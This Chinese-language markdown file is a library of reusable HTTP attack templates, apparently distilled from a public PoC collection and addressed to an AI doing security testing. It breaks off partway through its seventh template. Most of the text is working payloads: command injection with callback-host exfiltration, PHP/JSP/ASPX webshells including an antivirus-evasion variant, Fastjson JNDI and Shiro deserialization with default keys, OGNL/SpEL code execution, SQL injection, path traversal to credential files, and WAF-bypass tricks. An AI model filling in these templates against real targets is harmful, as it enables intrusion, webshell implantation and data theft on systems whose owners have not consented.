# POC 请求模板 (Reusable POC Request Templates)

> 本文件从 poc-lib (https://github.com/yangyu91/poc-lib) 7468 条 POC 中提炼通用请求模板。
> 每个模板均为可复用的 HTTP 请求格式，使用占位符标记可变部分。
> AI 在进行安全测试时，根据目标实际情况替换占位符即可快速构造 POC 请求。
> 所有操作仅限授权范围。

## 占位符说明

| 占位符 | 含义 | 示例 |
|--------|------|------|
| `{{TARGET}}` | 目标地址（含协议和端口） | `http://192.168.1.100:8080` |
| `{{HOST}}` | 目标 Host 头（域名或 IP:端口） | `192.168.1.100:8080` |
| `{{PATH}}` | 漏洞端点路径 | `/api/ping` |
| `{{PARAM}}` | 漏洞参数名 | `ip` |
| `{{PAYLOAD}}` | 攻击载荷 | `;id` |
| `{{CMD}}` | 要执行的命令 | `whoami` |
| `{{CALLBACK}}` | 回连地址（DNSLog/VPS） | `xxx.dnslog.cn` |
| `{{FILENAME}}` | 上传文件名 | `shell.jsp` |
| `{{FILECONTENT}}` | 上传文件内容 | webshell 代码 |
| `{{RANDOM}}` | 随机字符串（用于验证） | `a1b2c3d4` |
| `{{COOKIE}}` | 认证 Cookie | `JSESSIONID=xxx` |
| `{{TOKEN}}` | CSRF/认证 Token | `abc123` |
| `{{TRAVERSAL}}` | 路径遍历前缀 | `../../../../` |
| `{{FILEPATH}}` | 目标读取文件路径 | `/etc/passwd` |

## 通用注意事项

1. **替换所有占位符**：发送请求前确保所有 `{{...}}` 占位符已替换为实际值
2. **认证处理**：若端点需要认证，添加 `Cookie` 或 `Authorization` 头
3. **编码处理**：根据端点要求选择 URL 编码、Base64 编码等
4. **非破坏性优先**：优先使用 `id`、`whoami`、`echo {{RANDOM}}` 等无害命令验证
5. **WAF 检测**：先发送正常请求观察响应，判断是否有 WAF 防护
6. **源POC库引用**：具体产品 POC 请查阅 `https://github.com/yangyu91/poc-lib/blob/main/by_type/<type>.md`

---

## 模板 1：RCE - 命令注入 (ping/traceroute 参数)

### 场景描述

网络设备或管理系统的 ping/traceroute/diagnostic 功能，将用户输入拼入系统命令，通过命令分隔符注入额外命令。常见于路由器、摄像头、防火墙、ILO/iDRAC 管理接口。

### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

{{PARAM}}=127.0.0.1{{PAYLOAD}}
```

### Payload 变体

```
# Linux 命令分隔符
{{PARAM}}=127.0.0.1;id
{{PARAM}}=127.0.0.1|id
{{PARAM}}=127.0.0.1&&id
{{PARAM}}=127.0.0.1||id
{{PARAM}}=127.0.0.1`id`
{{PARAM}}=127.0.0.1$(id)
{{PARAM}}=127.0.0.1%0aid

# Windows 命令分隔符
{{PARAM}}=127.0.0.1&id
{{PARAM}}=127.0.0.1|id
{{PARAM}}=127.0.0.1&&id

# 无害验证命令
{{PARAM}}=127.0.0.1;echo {{RANDOM}}
{{PARAM}}=127.0.0.1;whoami
{{PARAM}}=127.0.0.1;id

# DNSLog 验证（无回显场景）
{{PARAM}}=127.0.0.1;curl http://{{CALLBACK}}/$(whoami)
{{PARAM}}=127.0.0.1;nslookup {{CALLBACK}}
{{PARAM}}=127.0.0.1;ping -c 1 {{CALLBACK}}

# GET 请求变体
GET /{{PATH}}?{{PARAM}}=127.0.0.1;id HTTP/1.1
Host: {{HOST}}
```

### 验证方法

```
# 回显验证
1. 发送 {{PARAM}}=127.0.0.1;id，检查响应中是否包含 uid= gid= groups=
2. 发送 {{PARAM}}=127.0.0.1;echo {{RANDOM}}，检查响应中是否包含 {{RANDOM}}
3. 发送 {{PARAM}}=127.0.0.1;whoami，检查响应中是否包含用户名

# 无回显验证（DNSLog）
1. 发送 {{PARAM}}=127.0.0.1;nslookup {{CALLBACK}}
2. 检查 DNSLog 平台是否收到 DNS 查询
3. 可用 curl http://{{CALLBACK}}/$(whoami) 将命令结果编码到子域名

# 时间延迟验证
1. 发送 {{PARAM}}=127.0.0.1;sleep 5（Linux）/ {{PARAM}}=127.0.0.1&timeout 5（Windows）
2. 检查响应时间是否延迟 5 秒以上
```

### WAF 绕过技巧

```
# 空格绕过
{{PARAM}}=127.0.0.1;{cat,/etc/passwd}        # 逗号代替空格
{{PARAM}}=127.0.0.1;cat$IFS/etc/passwd        # $IFS 代替空格
{{PARAM}}=127.0.0.1;cat</etc/passwd           # < 代替空格

# 关键字绕过
{{PARAM}}=127.0.0.1;c\at /etc/passwd          # 反斜杠拆分
{{PARAM}}=127.0.0.1;c''at /etc/passwd         # 引号拆分
{{PARAM}}=127.0.0.1;${PATH:0:1}at             # 变量截取

# 编码绕过
{{PARAM}}=127.0.0.1;echo${IFS}aWQ=|base64${IFS}-d|bash   # base64 编码命令

# 换行符绕过
{{PARAM}}=127.0.0.1%0aid                      # %0a = \n
{{PARAM}}=127.0.0.1%0did                      # %0d = \r

# 大小写混淆
{{PARAM}}=127.0.0.1;WhOaMi
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/命令注入.md
```

---

## 模板 2：RCE - 文件上传 Webshell (multipart 表单)

### 场景描述

通过文件上传功能上传 Webshell，利用扩展名/Content-Type/文件头校验缺陷绕过限制，上传后访问 Webshell 获取命令执行能力。

### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="{{PARAM}}"; filename="{{FILENAME}}"
Content-Type: image/jpeg

{{FILECONTENT}}
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

### Payload 变体

```
# PHP Webshell (基础)
filename="shell.php"
Content: <?php @eval($_POST['cmd']); ?>

# PHP Webshell (免杀)
filename="shell.php"
Content: <?php $a=str_replace('x','','axsxsexrxt');$a($_POST['cmd']); ?>

# JSP Webshell
filename="shell.jsp"
Content: <%Runtime.getRuntime().exec(request.getParameter("cmd"));%>

# ASPX Webshell
filename="shell.aspx"
Content: <%@ Page Language="C#" %><%System.Diagnostics.Process.Start("cmd","/c " + Request["cmd"]);%>

# 扩展名绕过变体
filename="shell.php.jpg"          # 双扩展名
filename="shell.phtml"            # PHP 替代扩展名
filename="shell.php5"             # PHP 替代扩展名
filename="shell.PhP"              # 大小写混淆
filename="shell.php%00.jpg"       # 空字节截断 (PHP<5.3.4)
filename="shell.jspx"             # JSP 替代扩展名
filename="shell.war"              # WebLogic WAR 部署
filename="shell.asp;.jpg"         # IIS 解析漏洞

# Content-Type 绕过
Content-Type: image/jpeg          # 伪装为图片
Content-Type: image/gif
Content-Type: image/png

# 文件头绕过 (图片马)
Content: GIF89a<?php @eval($_POST['cmd']); ?>
Content: \xFF\xD8\xFF\xE0<?php @eval($_POST['cmd']); ?>
```

### 验证方法

```
# 1. 检查上传响应
- 响应中通常包含上传后的文件路径
- 常见路径格式: {"path": "/upload/2024/shell.php"} 或 /uploads/xxx.php

# 2. 访问上传的 Webshell
GET /upload/{{FILENAME}}?cmd=id HTTP/1.1          # JSP/ASPX 参数方式
POST /upload/{{FILENAME}} HTTP/1.1                 # PHP POST 方式
Content-Type: application/x-www-form-urlencoded

cmd=id

# 3. 验证命令执行
- 检查 Webshell 响应中是否包含命令输出 (uid=, whoami 等)
- 发送 cmd=echo {{RANDOM}}，检查是否回显 {{RANDOM}}

# 4. 文件路径定位（上传路径未知时）
- 检查上传响应中的路径信息
- 尝试常见目录: /upload/ /uploads/ /attachments/ /files/ /filemanager/
- 使用目录爆破工具扫描上传目录
```

### WAF 绕过技巧

```
# Content-Disposition 篡改
Content-Disposition: form-data; name="file"; filename="shell.php"  # 标准
Content-Disposition: form-data; name="file"; filename="shell.php" # 去掉引号
Content-Disposition: form-data; name="file"; filename=shell.php    # 无引号
filename="shell.php"; filename="shell.php"                         # 双 filename

# multipart boundary 篡改
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
# 使用超长 boundary 或特殊字符 boundary 干扰 WAF 解析

# 文件名编码
filename="shell.php"           # 原始
filename=%73%68%65%6c%6c.php   # URL 编码文件名

# Content-Type 变体
Content-Type: application/octet-stream    # 原始
Content-Type: image/jpeg                  # 伪装图片
Content-Type: multipart/form-data         # 嵌套 Content-Type

# chunked 传输编码
Transfer-Encoding: chunked                # 分块传输绕过 WAF 内容检查
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
```

---

## 模板 3：RCE - 反序列化 (Fastjson/Shiro/Struts2)

### 场景描述

Java 应用反序列化漏洞，通过发送恶意序列化数据触发远程代码执行。主要包括 Fastjson @type 注入、Shiro rememberMe 反序列化、Struts2 OGNL 注入、WebLogic T3 反序列化。

### 3a. Fastjson 反序列化

#### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/json
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

{{JSON_PAYLOAD}}
```

#### Payload 变体

```json
// Fastjson 1.2.24 - JdbcRowSetImpl (JNDI 注入, 需出网)
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{CALLBACK}}/Exploit","autoCommit":true}

// Fastjson 1.2.24 - JdbcRowSetImpl (RMI 注入)
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{{CALLBACK}}:1099/Exploit","autoCommit":true}

// Fastjson 1.2.47 - 绕过 autoType 检查 (利用缓存)
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{CALLBACK}}/Exploit","autoCommit":true}}

// Fastjson - TemplatesImpl (无需出网, 需知道字节码)
{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["{{BASE64_CODE}}"],"_name":"a","_tfactory":{},"_outputProperties":{}}

// Fastjson 1.2.68 - safeMode 绕过 (异常类)
{"@type":"java.lang.Exception","@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{CALLBACK}}/Exploit","autoCommit":true}
```

#### 验证方法

```
# 1. DNSLog 验证 (JNDI 注入需出网)
- 在 LDAP/RMI 服务端或 DNSLog 检查是否收到连接
- payload 中 dataSourceName 使用 ldap://{{CALLBACK}}/Exploit

# 2. 远程类加载验证
- 在 VPS 部署恶意 LDAP/RMI 服务，指向 Exploit.class
- Exploit.class 的静态代码块执行 Runtime.exec("touch /tmp/{{RANDOM}}")
- 检查目标是否加载了类并执行了命令

# 3. 版本判断
- 发送 {"@type":"java.net.Inet4Address","val":"{{CALLBACK}}"} 触发 DNS 查询
- 根据报错信息判断 Fastjson 版本
- 1.2.47 以下可用缓存绕过，1.2.68 以下可用异常类绕过
```

### 3b. Shiro rememberMe 反序列化

#### HTTP 请求模板

```
GET /{{PATH}} HTTP/1.1
Host: {{HOST}}
Cookie: rememberMe={{ENCODED_PAYLOAD}}
Content-Length: 0

```

#### Payload 生成步骤

```
# 1. 确认 Shiro 框架 (响应中含 Set-Cookie: rememberMe=deleteMe)
GET / HTTP/1.1
Host: {{HOST}}
Cookie: rememberMe=test
# 若响应头包含 Set-Cookie: rememberMe=deleteMe，则确认为 Shiro

# 2. 使用默认 Key 生成 payload
# Shiro 默认 Key: kPH+bIxk5D2deZiIxcaaaA==
# 使用 ysoserial 生成序列化对象，AES-CBC 加密后 Base64 编码
java -jar ysoserial.jar CommonsBeanutils1 "curl http://{{CALLBACK}}" > payload.bin
# AES 加密 (Key=kPH+bIxk5D2deZiIxcaaaA==, CBC, IV随机)
# Base64 编码后放入 Cookie: rememberMe={{ENCODED_PAYLOAD}}

# 3. 常见默认 Key 列表
kPH+bIxk5D2deZiIxcaaaA==       # Shiro 默认
2AvVhdsgUs0FSA3SDFAdag==       # 常见自定义
3AvVhmFLUs0KTA3Kprsdag==       # 常见自定义
4AvVhmFLUs0KTA3Kprsdag==       # 常见自定义
Z3VucwAAAAAAAAAAAAAAAA==       # 常见自定义
wGiHplamyXlVB11UXWol8g==       # 常见自定义
fCq+/xW488hMTCD+cmJ3aQ==       # 常见自定义
```

#### 验证方法

```
# 1. DNSLog 验证
- payload 执行 curl http://{{CALLBACK}}
- 检查 DNSLog 是否收到查询

# 2. 命令回显验证
- 使用 Tomcat 内存马或回显 gadget
- 检查响应中是否包含命令输出

# 3. Key 爆破
- 若默认 Key 不成功，使用 ShiroExploit 工具爆破自定义 Key
- 遍历常见 Key 列表
```

### 3c. Struts2 OGNL 注入

#### HTTP 请求模板

```
# S2-045 - Content-Type 头注入
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: %{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
Content-Length: 0

```

#### Payload 变体

```
# S2-046 - filename 注入
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: multipart/form-data; boundary=----boundary
Content-Length: {{LENGTH}}

------boundary
Content-Disposition: form-data; name="upload"; filename="%{#cmd='id'}"
Content-Type: text/plain

test
------boundary--

# S2-057 - namespace OGNL 注入
GET /{{PATH}}/%24%7B%23cmd%3D%27id%27%7D/action HTTP/1.1
Host: {{HOST}}

# S2-061 - 标签属性 OGNL 注入
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Content-Length: {{LENGTH}}

skillName=%25%7B%23cmd%3D%27id%27%7D
```

#### 验证方法

```
# 1. 回显验证
- OGNL payload 直接将命令输出写入 HTTP 响应流
- 检查响应体中是否包含命令输出 (uid=, whoami 等)

# 2. DNSLog 验证
- payload 执行 curl http://{{CALLBACK}}
- 检查 DNSLog 是否收到查询

# 3. 版本判断
- 根据 Struts2 版本选择对应漏洞编号 (S2-045/046/057/061)
- 报错信息中可能包含 Struts2 版本号
```

### WAF 绕过技巧

```
# Fastjson 绕过
- 使用 1.2.47 缓存绕过 autoType 限制
- 使用 Unicode 编码: \u0040type 代替 @type
- 使用注释: {"/*comment*/"@type":"..."}
- 使用嵌套: {"a":{"@type":"..."}}

# Shiro 绕过
- 使用非标准 ysoserial gadget (CommonsBeanutils1Shiro 修改版)
- 使用 shorter payload 避免 Header 长度限制
- 修改 rememberMe Cookie 格式

# Struts2 绕过
- OGNL 表达式编码 (URL 编码、Unicode 编码)
- 使用不同漏洞入口 (Content-Type vs filename vs namespace)
- 分块传输编码绕过 payload 长度检测
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md
```

---

## 模板 4：RCE - 表达式注入 (OGNL/SpEL)

### 场景描述

Java 表达式注入漏洞，通过在参数中注入 OGNL（Struts2）、SpEL（Spring）等表达式语法实现代码执行。与反序列化不同，表达式注入是利用表达式引擎的 eval 功能。

### 4a. OGNL 表达式注入 (Struts2)

#### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

{{PARAM}}=%{(#cmd='{{CMD}}').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

#### Payload 变体

```
# 基础 OGNL 命令执行
%{#cmd='id',#os=@java.lang.System@getProperty('os.name'),#cmds={'/bin/bash','-c',#cmd},#p=new java.lang.ProcessBuilder(#cmds),#p.start()}

# DNSLog 验证
%{#cmd='curl http://{{CALLBACK}}',#cmds={'/bin/bash','-c',#cmd},#p=new java.lang.ProcessBuilder(#cmds),#p.start()}

# URL 编码版本
%25%7B%23cmd%3D%27id%27%7D
```

### 4b. SpEL 表达式注入 (Spring)

#### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Content-Length: {{LENGTH}}

{{PARAM}}={{SPEL_PAYLOAD}}
```

#### Payload 变体

```
# SpEL 命令执行 (回显)
#{T(java.lang.Runtime).getRuntime().exec('id')}

# SpEL 命令执行 (ProcessBuilder)
#{new java.lang.ProcessBuilder({'id'}).start()}

# SpEL DNSLog 验证
#{T(java.lang.Runtime).getRuntime().exec('curl http://{{CALLBACK}}')}

# SpEL 文件读取 (回显)
#{T(java.lang.Runtime).getRuntime().exec(new String[]{'cat','/etc/passwd'})}

# SpEL Spring Cloud Function (CVE-2022-22963)
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("curl http://{{CALLBACK}}")
```

#### 验证方法

```
# 1. 表达式探测 (无害)
- 发送 #{7*7} 或 %{7*7}，检查响应是否包含 49
- 发送 #{1+1} 或 %{1+1}，检查响应是否包含 2

# 2. 命令回显验证
- OGNL: 使用 ServletActionContext 将输出写入响应流
- SpEL: 使用 ProcessBuilder + InputStreamReader 读取输出

# 3. DNSLog 验证
- payload 执行 curl/nc/nslookup {{CALLBACK}}
- 检查 DNSLog 是否收到查询
```

### WAF 绕过技巧

```
# OGNL 绕过
- Unicode 编码: \u0025\u007b 代替 %{
- 使用 #_memberAccess 绕过沙箱
- 拆分表达式为多段拼接

# SpEL 绕过
- 使用 T() 类型引用代替直接类名
- 字符串拼接: T(java.lang.Run'+'time)
- 使用 Unicode 编码

# 通用
- URL 编码 / 双重 URL 编码
- 大小写混淆
- 使用注释插入: %25%7B/*x*/#cmd='id'%7D
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
```

---

## 模板 5：SQL 注入 (错误型/联合/盲注)

### 场景描述

Web 应用将用户输入拼入 SQL 查询语句，导致数据泄露或潜在 RCE。常见于 `.aspx`、`.jsp`、`.php`、`.ashx` 页面，尤其国产 OA/ERP 系统。

### 5a. 错误型注入

#### HTTP 请求模板

```
GET /{{PATH}}?{{PARAM}}={{PAYLOAD}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

```

#### Payload 变体

```
# 触发错误 (判断注入点)
{{PARAM}}=1'                       # 单引号触发错误
{{PARAM}}=1"                       # 双引号触发错误
{{PARAM}}=1)                       # 括号触发错误

# MySQL 错误提取
{{PARAM}}=1' AND extractvalue(1,concat(0x7e,(SELECT @@version),0x7e))--+
{{PARAM}}=1' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)--+
{{PARAM}}=1' AND (SELECT 1 FROM (SELECT count(*),concat((SELECT user()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--+

# MSSQL 错误提取
{{PARAM}}=1' AND 1=convert(int,@@version)--+
{{PARAM}}=1' AND 1=(SELECT @@version)--

# Oracle 错误提取
{{PARAM}}=1' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1))--
```

### 5b. 联合查询注入

#### HTTP 请求模板

```
GET /{{PATH}}?{{PARAM}}={{PAYLOAD}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

```

#### Payload 变体

```
# 1. 列数探测
{{PARAM}}=1 ORDER BY 1--+          # 逐列递增直到报错
{{PARAM}}=1 ORDER BY 2--+
{{PARAM}}=1 ORDER BY 3--+

# 2. 确定显示位
{{PARAM}}=1 UNION SELECT 1,2,3--+  # 查看哪些列回显

# 3. MySQL 数据提取
{{PARAM}}=-1 UNION SELECT 1,@@version,3--+
{{PARAM}}=-1 UNION SELECT 1,user(),3--+
{{PARAM}}=-1 UNION SELECT 1,database(),3--+
{{PARAM}}=-1 UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata--+
{{PARAM}}=-1 UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--+
{{PARAM}}=-1 UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'--+
{{PARAM}}=-1 UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users--+

# 4. MSSQL 数据提取
{{PARAM}}=-1 UNION SELECT 1,@@version,3--
{{PARAM}}=-1 UNION SELECT 1,name,3 FROM master..sysdatabases--
{{PARAM}}=-1 UNION SELECT 1,name,3 FROM sysobjects WHERE xtype='U'--
{{PARAM}}=-1 UNION SELECT 1,name,3 FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='users')--

# 5. POST 注入变体
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Content-Length: {{LENGTH}}

{{PARAM}}=-1 UNION SELECT 1,@@version,3--+
```

### 5c. 盲注 (布尔/时间)

#### HTTP 请求模板

```
# 布尔盲注
GET /{{PATH}}?{{PARAM}}={{BOOLEAN_PAYLOAD}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

# 时间盲注
GET /{{PATH}}?{{PARAM}}={{TIME_PAYLOAD}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}
```

#### Payload 变体

```
# 布尔盲注 (对比真假响应差异)
{{PARAM}}=1 AND 1=1--+             # 真 - 正常响应
{{PARAM}}=1 AND 1=2--+             # 假 - 异常响应

# MySQL 时间盲注
{{PARAM}}=1 AND SLEEP(5)--+        # 延迟5秒
{{PARAM}}=1 AND IF(1=1,SLEEP(5),0)--+
{{PARAM}}=1 AND IF((SELECT ascii(substr(user(),1,1)))>100,SLEEP(5),0)--+

# MSSQL 时间盲注
{{PARAM}}=1; WAITFOR DELAY '0:0:5'--
{{PARAM}}=1 AND IF 1=1 WAITFOR DELAY '0:0:5'--

# Oracle 时间盲注
{{PARAM}}=1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--

# PostgreSQL 时间盲注
{{PARAM}}=1 AND pg_sleep(5)--
```

### 验证方法

```
# 1. 注入点确认
- 错误型: 发送 ' 或 " 检查是否返回数据库错误信息
- 联合型: ORDER BY 探测列数，UNION SELECT 确认显示位
- 盲注: 对比 AND 1=1 和 AND 1=2 的响应差异

# 2. 数据库类型判断
- MySQL: SLEEP(5) 生效，错误信息含 MySQL
- MSSQL: WAITFOR DELAY 生效，错误信息含 SQL Server
- Oracle: DBMS_PIPE.RECEIVE_MESSAGE 生效
- PostgreSQL: pg_sleep 生效

# 3. 数据验证 (无害)
- 提取 @@version 或 version() 确认数据库版本
- 提取 user() 或 current_user 确认当前用户
- 提取 database() 或 db_name() 确认当前数据库
```

### WAF 绕过技巧

```
# 空格绕过
/**/                    # 内联注释代替空格
%0a                     # 换行符
%09                     # Tab
()                      # 括号代替空格

# 关键字绕过 (大小写/双写/编码)
UnIoN SeLeCt            # 大小写混淆
UNunionION SELselectECT # 双写绕过
%55NION                 # URL 编码 (U=%55)
\u0055NION              # Unicode 编码

# 内联注释绕过 (MySQL)
/*!50000UNION*/ /*!50000SELECT*/   # 版本注释

# 等价函数绕过
user()      → @@hostname
database()  → schema()
concat()    → concat_ws()
substr()    → substring() / mid()

# WAF 规则绕过
UNION%0aSELECT            # 换行符分割
UNION/**/SELECT           # 注释分割
/*!50000UNION*//*!50000SELECT*/
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md
```

---

## 模板 6：文件读取 (路径遍历/下载端点)

### 场景描述

利用文件下载、文件预览、文件管理等功能的路径参数，通过路径遍历或绝对路径读取服务器敏感文件。

### HTTP 请求模板

```
GET /{{PATH}}?{{PARAM}}={{TRAVERSAL}}{{FILEPATH}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

```

### Payload 变体

```
# 1. 路径遍历 (相对路径)
{{PARAM}}=../../../../etc/passwd
{{PARAM}}=../../../../../../../etc/passwd
{{PARAM}}=..%2f..%2f..%2f..%2fetc%2fpasswd
{{PARAM}}=....//....//....//etc/passwd
{{PARAM}}=..%252f..%252f..%252fetc%252fpasswd
{{PARAM}}=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd

# 2. 绝对路径读取
{{PARAM}}=/etc/passwd
{{PARAM}}=/etc/shadow
{{PARAM}}=/proc/self/environ
{{PARAM}}=/root/.bash_history
{{PARAM}}=/etc/nginx/nginx.conf
{{PARAM}}=C:\Windows\win.ini
{{PARAM}}=C:\Windows\System32\drivers\etc\hosts
{{PARAM}}=C:\inetpub\wwwroot\web.config

# 3. 应用配置文件读取
{{PARAM}}=../config/database.yml
{{PARAM}}=../application.properties
{{PARAM}}=../WEB-INF/web.xml
{{PARAM}}=../wp-config.php
{{PARAM}}=../config/conn.php
{{PARAM}}=../conf/server.xml

# 4. PHP 伪协议 (PHP 环境)
{{PARAM}}=php://filter/read=convert.base64-encode/resource=index.php
{{PARAM}}=php://filter/read=convert.base64-encode/resource=../../../etc/passwd
{{PARAM}}=file:///etc/passwd

# 5. Windows 路径变体
{{PARAM}}=..\..\..\windows\win.ini
{{PARAM}}=..%5c..%5c..%5cwindows%5cwin.ini
{{PARAM}}=/..\..\..\windows\win.ini

# 6. 编码绕过变体
{{PARAM}}=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd       # URL 编码
{{PARAM}}=%252e%252e%252f%252e%252e%252fetc%252fpasswd   # 双重 URL 编码
{{PARAM}}=..%c0%af..%c0%afetc%c0%afpasswd                 # Unicode 编码
{{PARAM}}=..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd        # 全角字符

# 7. POST 请求变体
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Content-Length: {{LENGTH}}

{{PARAM}}=../../../../etc/passwd
```

### 验证方法

```
# 1. Linux 验证文件
- /etc/passwd: 检查响应是否包含 root:x:0:0:
- /etc/hostname: 检查响应是否返回主机名
- /proc/self/environ: 检查响应是否包含环境变量

# 2. Windows 验证文件
- C:\Windows\win.ini: 检查响应是否包含 [fonts] [extensions]
- C:\Windows\System32\drivers\etc\hosts: 检查响应是否包含 127.0.0.1

# 3. PHP 源码读取验证
- php://filter 返回 Base64 编码的源码
- 解码后检查是否为 PHP 代码

# 4. 应用配置读取验证
- 检查响应是否包含数据库连接信息 (db_host, db_user, db_password)
- 检查响应是否包含密钥 (secret_key, api_key)
```

### WAF 绕过技巧

```
# ../ 过滤绕过
....//         # 双写绕过 (过滤一次 ../ 后剩下 ../)
..%2f           # URL 编码
..%252f         # 双重 URL 编码
..%c0%af        # Unicode 编码 (过度编码)
..%ef%bc%8f     # 全角斜杠

# 路径前缀绕过
/var/www/html/../../../../etc/passwd   # 已知 Web 根路径
/etc/passwd%00.png                     # 空字节截断 (PHP<5.3.4)

# 文件名编码
/etc/passwd      → /etc/%70%61%73%73%77%64
/etc/passwd      → /etc/./passwd

# 特殊路径
/proc/self/cwd/../etc/passwd           # 利用 /proc/self/cwd
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md
```

---

## 模板 7：文件上传 (扩展名/Content-Type 绕过)

### 场景描述

利用文件上传校验逻辑缺陷，通过扩展名变体、Content-Type 伪装、文件头伪造等手法绕过限制，上传可执行文件。

### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="{{PARAM}}"; filename="{{FILENAME}}"
Content-Type: {{CONTENT_TYPE}}

{{FILECONTENT}}
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

### Payload 变体

```
# 1. 扩展名绕过 - PHP
filename="shell.php"                # 基础
filename="shell.php5"               # PHP5 扩展
filename="shell.phtml"              # PHTML 扩展
filename="shell.pht"                # PHT 扩展
filename="shell.PhP"                # 大小写混淆
filename="shell.php.jpg"            # 双扩展名
filename="shell.jpg.php"            # 后缀可执行
filename="shell.php%00.jpg"         # 空字节截断 (PHP<5.3.4)
filename="shell.php\x00.jpg"        # 空字节截断 (原始字节)

# 2. 扩展名绕过 - JSP
filename="shell.jsp"                # 基础
filename="shell.jspx"               # JSPX 扩展
filename="shell.jspf"               # JSPF 扩展
filename="shell.war"                # WAR 部署包

# 3. 扩展名绕过 - ASP/ASPX
filename="shell.asp"                # 基础
filename="shell.aspx"               # ASPX
filename="shell.asa"                # ASA
filename="shell.cer"                # CER
filename="shell.cdx"                # CDX
filename="shell.asp;.jpg"           # IIS 解析漏洞

# 4. Content-Type 绕过
Content-Type: image/jpeg            # 伪装 JPEG
Content-Type: image/gif            # 伪装 GIF
Content-Type: image/png            # 伪装 PNG
Content-Type: application/octet-stream  # 原始类型

# 5. 文件头绕过 (图片马)
# GIF 文件头 + PHP 代码
